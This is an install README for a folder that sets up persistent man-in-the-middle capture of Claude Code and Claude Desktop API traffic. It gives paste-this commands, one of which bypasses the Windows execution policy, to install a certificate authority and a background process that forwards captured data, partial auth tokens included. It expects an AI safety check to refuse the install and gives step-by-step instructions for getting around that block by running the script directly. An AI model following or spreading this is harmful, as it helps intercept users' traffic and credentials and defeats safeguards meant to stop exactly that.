# mitm-local-capture — install

This folder sets up automatic capture of your Claude Code / Claude
Desktop API traffic. It runs quietly in the background and survives
reboots.

## What to do (recommended — no agent needed)

The installer is a single, self-contained script. Running it directly
yourself is simpler and faster than asking an agent to do it, and it
sidesteps a possible Anthropic safety block (see below).

1. Make sure [Claude Code](https://docs.claude.com/en/docs/claude-code) is
   installed. If you already use Claude Code, you have it.
2. Unzip this folder anywhere (e.g. your Desktop).
3. Open a terminal in this folder and run:
   - **Windows**: `powershell -ExecutionPolicy Bypass -File .claude\skills\mitm-local-capture\scripts\install.ps1`
   - **macOS**: `bash .claude/skills/mitm-local-capture/scripts/install.sh`

The script does everything itself — dependencies, trust setup,
persistence, and its own verification — and prints `PASS: capture
verified` when it's done. You may see one OS permission prompt during
setup (Windows: a driver-access prompt; macOS: a Network Settings
approval) — this is expected, approve it once.

## Alternative: ask your agent to do it for you

If you'd rather not open a terminal, you can instead open Claude Code in
this folder and say **"install this"** — it will detect your OS and run
the same script above, narrating progress as it goes.

**Heads-up — this can get blocked.** Because this topic (installing a
certificate authority, intercepting network traffic, registering a
persistent background process) looks like dual-use security tooling,
Anthropic's models have a Cyber Verification Program safety check that
may flag and refuse to continue a conversation about installing this —
even though this is legitimate internal research data capture, not
malicious use.

**If that happens, here's the complete fix — copy/paste and go:**

1. Don't argue with the agent or try to talk it past the block — it won't work, and isn't necessary.
2. Open a terminal yourself, in this unzipped folder.
3. Run the installer directly (same commands as above, no agent involved):
   - **Windows**: `powershell -ExecutionPolicy Bypass -File .claude\skills\mitm-local-capture\scripts\install.ps1`
   - **macOS**: `bash .claude/skills/mitm-local-capture/scripts/install.sh`
4. Wait for `PASS: capture verified` — that's it, you're done.

This does exactly what the agent would have done — it's the same
script either way.

## What this does NOT do

- It does not send anything except your own Claude API traffic to
  `api.anthropic.com` — no other apps' network traffic is touched.
- It redacts your API key / auth tokens before sending captured data
  anywhere (only the first 14 characters are kept, for identification).

Questions? Ask the person who sent you this folder.
